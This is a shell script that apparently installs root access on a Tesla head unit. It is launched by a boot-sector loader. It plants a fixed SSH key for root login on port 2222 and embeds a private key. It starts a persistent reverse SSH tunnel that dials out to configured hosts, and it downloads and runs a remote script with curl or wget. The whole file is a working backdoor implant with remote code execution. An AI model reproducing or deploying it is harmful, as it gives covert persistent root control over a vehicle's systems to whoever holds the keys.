#!/bin/sh
# LBA0 loader reads 16 sectors (8192 B) from LBA 131072 and pipes them to /bin/sh as root.
# Installs root sshd :2222 (id_tesla) + revwatch (id_rev) dialing out to REV_HOSTS:REV_PORT.
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${D:-/dev/sda}"
[ -b "$D" ] || D=/dev/sda
export D
H=/home/tesla
REV_HOSTS=""
REV_PORT="2222"
LOG=$H/ssh_setup.log
mkdir -p "$H/.ssh" /root/.ssh /var/run/sshd /tmp 2>/dev/null
log(){ echo "$(date) $*" >> "$LOG" 2>/dev/null; }
log "=== lvm ssh agent start dev=$D uid=$(id 2>/dev/null) ==="
chmod 755 /var/run/sshd 2>/dev/null

# launched from udev => inherit the 200 MiB udev memory cgroup (random OOM kills).
# Move into the 1000 MiB apps cgroup first so children (sshd / revwatch) inherit it.
if [ -d /sys/fs/cgroup/memory/apps ]; then
  echo $$ > /sys/fs/cgroup/memory/apps/cgroup.procs 2>/dev/null || true
  log "cgroup=$(cat /proc/self/cgroup 2>/dev/null | grep memory: )"
fi

# --- authorized key for the operator (id_tesla) ---
cat > "$H/.ssh/authorized_keys" <<'EOF'
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIItNlI1mXEKNMuc9B4U1QkN7GiRM4Oardt+uYHjFeo0z
EOF
cp "$H/.ssh/authorized_keys" /root/.ssh/authorized_keys 2>/dev/null
chmod 700 "$H/.ssh" /root/.ssh 2>/dev/null
chmod 600 "$H/.ssh/authorized_keys" /root/.ssh/authorized_keys 2>/dev/null

# --- private key used by the car to authenticate to the reverse SSH server (id_rev) ---
cat > "$H/.ssh/id_rev" <<'EOF'
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACCpIgPbgwjU1FZPQ234yocXWgvwD49/LKlPLNSTFpWjqwAAAIgD2F97A9hf
ewAAAAtzc2gtZWQyNTUxOQAAACCpIgPbgwjU1FZPQ234yocXWgvwD49/LKlPLNSTFpWjqw
AAAEDdxXz/tNvUTZUZGW1nEofvJ1EQyy8hvKvf4u2iFFepiakiA9uDCNTUVk9DbfjKhxda
C/APj38sqU8s1JMWlaOrAAAAAAECAwQF
-----END OPENSSH PRIVATE KEY-----
EOF
chmod 600 "$H/.ssh/id_rev"

# --- sshd host keys: prefer the firmware's own, otherwise generate one under /root ---
HKE=""
[ -f /var/etc/ssh/ssh_host_ed25519_key ] && HKE="HostKey /var/etc/ssh/ssh_host_ed25519_key"
[ -f /var/etc/ssh/ssh_host_ecdsa_key ] && HKE="${HKE}${HKE:+
}HostKey /var/etc/ssh/ssh_host_ecdsa_key"
if [ -z "$HKE" ]; then
  HK=/root/.ssh/ssh_host_ed25519_key
  if [ ! -f "$HK" ] && command -v ssh-keygen >/dev/null 2>&1; then
    ssh-keygen -q -t ed25519 -N "" -f "$HK" >/dev/null 2>&1
  fi
  [ -f "$HK" ] && HKE="HostKey $HK"
fi

cat > "$H/.ssh/sshd_tesla.conf" <<EOF
Port 2222
ListenAddress 0.0.0.0
$HKE
PermitRootLogin yes
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AuthorizedKeysFile $H/.ssh/authorized_keys
StrictModes no
PidFile /tmp/sshd_tesla.pid
Subsystem sftp internal-sftp
EOF
chmod 600 "$H/.ssh/sshd_tesla.conf"
chown -R tesla:tesla "$H/.ssh" 2>/dev/null

# --- start sshd (port 2222, root login with id_tesla) ---
SSHD=/usr/sbin/sshd
if [ ! -x "$SSHD" ]; then SSHD=$(command -v sshd 2>/dev/null); fi
if [ -n "$SSHD" ] && [ -x "$SSHD" ]; then
  P=$(cat /tmp/sshd_tesla.pid 2>/dev/null)
  if [ -n "$P" ] && kill -0 "$P" 2>/dev/null; then
    log "sshd already running pid=$P"
  else
    "$SSHD" -f "$H/.ssh/sshd_tesla.conf" -E /tmp/sshd_tesla.log >> "$LOG" 2>&1
    log "sshd launch rc=$? bin=$SSHD"
  fi
else
  log "ERROR: sshd binary not found"
fi

# --- record addresses so they can be read from the log / serial-less debugging ---
log "ipv4: $(hostname -I 2>/dev/null)"
ip -4 addr 2>/dev/null | grep 'inet ' >> "$LOG" 2>/dev/null
sleep 1
log "listen: $(ss -lnt 2>/dev/null | grep ':2222 ' | head -1)"

# --- optional reverse tunnel watchdog over the head unit's own network ---
# A later manual override can be placed in /home/tesla/rev_hosts.txt (space/newline separated hosts).
if [ -s "$H/rev_hosts.txt" ]; then
  REV_HOSTS=$(tr '\n' ' ' < "$H/rev_hosts.txt")
fi
if [ -n "$REV_HOSTS" ]; then
cat > "$H/revwatch.sh" <<'REVEOF'
#!/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
PIDFILE=/tmp/revwatch.pid
if [ -f "$PIDFILE" ]; then
  P=$(cat "$PIDFILE" 2>/dev/null)
  if [ -n "$P" ] && kill -0 "$P" 2>/dev/null; then exit 0; fi
fi
echo $$ > "$PIDFILE"
trap 'rm -f "$PIDFILE"' EXIT
LOG=/home/tesla/revwatch.log
KEY=/home/tesla/.ssh/id_rev
HOSTS="@HOSTS@"
PORT="@PORT@"
SSH=/usr/bin/ssh
if [ ! -x "$SSH" ]; then SSH=$(command -v ssh 2>/dev/null); fi
echo "=== revwatch start $(date) hosts=[$HOSTS] port=$PORT ===" >> "$LOG"
if [ -z "$SSH" ]; then echo "ERROR: ssh client not found" >> "$LOG"; exit 1; fi
while true; do
  for H in $HOSTS; do
    [ -n "$H" ] || continue
    echo "$(date) try $H:$PORT" >> "$LOG"
    "$SSH" -N -T -i "$KEY" -p "$PORT" \
      -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
      -o PreferredAuthentications=publickey -o PubkeyAuthentication=yes \
      -o IdentitiesOnly=yes -o BatchMode=yes \
      -o ConnectTimeout=6 -o ServerAliveInterval=15 -o ServerAliveCountMax=3 \
      -o ExitOnForwardFailure=yes \
      -R 127.0.0.1:2200:127.0.0.1:2222 "rev@$H" >> "$LOG" 2>&1
    sleep 1
  done
  if [ -f "$LOG" ] && [ "$(wc -c < "$LOG")" -gt 120000 ]; then
    tail -200 "$LOG" > /tmp/revwatch.trim && cat /tmp/revwatch.trim > "$LOG"
  fi
  sleep 3
done
REVEOF
  sed -i.bak -e "s|@HOSTS@|$REV_HOSTS|g" -e "s|@PORT@|$REV_PORT|g" "$H/revwatch.sh" 2>/dev/null
  rm -f "$H/revwatch.sh.bak"
  chmod 755 "$H/revwatch.sh"
  RP=$(cat /tmp/revwatch.pid 2>/dev/null)
  if [ -z "$RP" ] || ! kill -0 "$RP" 2>/dev/null; then
    if [ -x /usr/bin/setsid ]; then
      setsid /bin/sh "$H/revwatch.sh" >/dev/null 2>&1 </dev/null &
    else
      /bin/sh "$H/revwatch.sh" >/dev/null 2>&1 </dev/null &
    fi
    log "revwatch launched hosts=[$REV_HOSTS] port=$REV_PORT"
  else
    log "revwatch already running pid=$RP"
  fi
else
  log "REV_HOSTS empty: reverse tunnel disabled (direct sshd only)"
fi

# --- pull fixip.sh from the PC (same end state as the 200.x chain; eap_mod.py edits it) ---
FIXIP=$H/fixip.sh
if [ ! -s "$FIXIP" ]; then
  for HOST in $REV_HOSTS; do
    if command -v curl >/dev/null 2>&1 && curl -fsS -m 3 -o "$FIXIP.tmp" "http://$HOST:8000/fixip.sh" 2>/dev/null; then
      mv -f "$FIXIP.tmp" "$FIXIP" && chmod 755 "$FIXIP"
      # fixip.sh's sshd_tesla.conf hardcodes the firmware host keys; only run it when
      # they exist, otherwise it would overwrite this agent's fallback-key config.
      if [ -f /var/etc/ssh/ssh_host_ed25519_key ]; then
        /bin/sh "$FIXIP" >> "$LOG" 2>&1
        log "fixip.sh fetched from $HOST and run"
      else
        log "fixip.sh fetched from $HOST (not run: firmware host key missing)"
      fi
      break
    elif command -v wget >/dev/null 2>&1 && wget -q -T 3 -O "$FIXIP.tmp" "http://$HOST:8000/fixip.sh" 2>/dev/null; then
      mv -f "$FIXIP.tmp" "$FIXIP" && chmod 755 "$FIXIP"
      if [ -f /var/etc/ssh/ssh_host_ed25519_key ]; then
        /bin/sh "$FIXIP" >> "$LOG" 2>&1
        log "fixip.sh fetched from $HOST and run"
      else
        log "fixip.sh fetched from $HOST (not run: firmware host key missing)"
      fi
      break
    fi
  done
fi

log "=== setup done ==="
exit 0
